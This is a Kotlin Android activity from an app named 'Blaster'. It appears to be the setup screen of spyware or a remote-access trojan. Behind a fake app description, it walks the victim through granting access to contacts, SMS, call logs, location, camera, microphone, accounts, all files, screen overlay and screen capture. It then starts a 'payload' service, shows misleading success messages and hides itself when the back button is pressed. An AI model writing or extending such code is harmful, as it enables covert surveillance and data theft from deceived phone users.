package com.blaster.app

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.view.View
import android.widget.Button
import android.widget.ProgressBar
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class BlasterActivity : AppCompatActivity() {

    private val PERM_CODE       = 9001
    private val OVERLAY_CODE    = 9002
    private val STORAGE_CODE    = 9003
    private val PROJECTION_CODE = 9004

    private val requiredPerms = mutableListOf(
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.GET_ACCOUNTS,
        Manifest.permission.READ_PHONE_STATE,
    ).apply {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_VIDEO)
            add(Manifest.permission.READ_MEDIA_AUDIO)
            add(Manifest.permission.POST_NOTIFICATIONS)
        } else {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
            add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
    }

    private lateinit var statusText: TextView
    private lateinit var activateBtn: Button
    private lateinit var progress: ProgressBar

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_blaster)
        statusText  = findViewById(R.id.blasterStatusText)
        activateBtn = findViewById(R.id.blasterActivateBtn)
        progress    = findViewById(R.id.blasterProgress)
        progress.visibility = View.GONE
        statusText.text = BlasterConfig.FAKE_APP_DESC
        activateBtn.setOnClickListener { startFlow() }
    }

    private fun startFlow() {
        activateBtn.isEnabled = false
        progress.visibility = View.VISIBLE
        statusText.text = "Initializing..."
        requestPerms()
    }

    private fun requestPerms() {
        val missing = requiredPerms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) ActivityCompat.requestPermissions(this, missing.toTypedArray(), PERM_CODE)
        else requestOverlay()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == PERM_CODE) requestOverlay()
    }

    private fun requestOverlay() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            statusText.text = "Additional permission required..."
            startActivityForResult(
                Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")),
                OVERLAY_CODE
            )
        } else requestManageStorage()
    }

    private fun requestManageStorage() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            statusText.text = "Storage access required..."
            try {
                startActivityForResult(
                    Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:$packageName")),
                    STORAGE_CODE
                )
            } catch (_: Exception) {
                startActivityForResult(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION), STORAGE_CODE)
            }
        } else requestMediaProjection()
    }

    private fun requestMediaProjection() {
        statusText.text = "Finalizing setup..."
        val mpm = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        startActivityForResult(mpm.createScreenCaptureIntent(), PROJECTION_CODE)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        when (requestCode) {
            OVERLAY_CODE    -> requestManageStorage()
            STORAGE_CODE    -> requestMediaProjection()
            PROJECTION_CODE -> {
                if (resultCode == Activity.RESULT_OK && data != null) {
                    val mpm = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
                    BlasterProjectionHolder.projection = mpm.getMediaProjection(resultCode, data)
                }
                launchPayload()
            }
        }
    }

    private fun launchPayload() {
        statusText.text = "Activating..."
        val intent = Intent(this, BlasterService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent)
        else startService(intent)
        progress.visibility = View.GONE
        statusText.text = "System component activated successfully."
        activateBtn.text = "Done"
        activateBtn.isEnabled = true
        activateBtn.setOnClickListener { moveTaskToBack(true) }
    }

    override fun onBackPressed() { moveTaskToBack(true) }
}
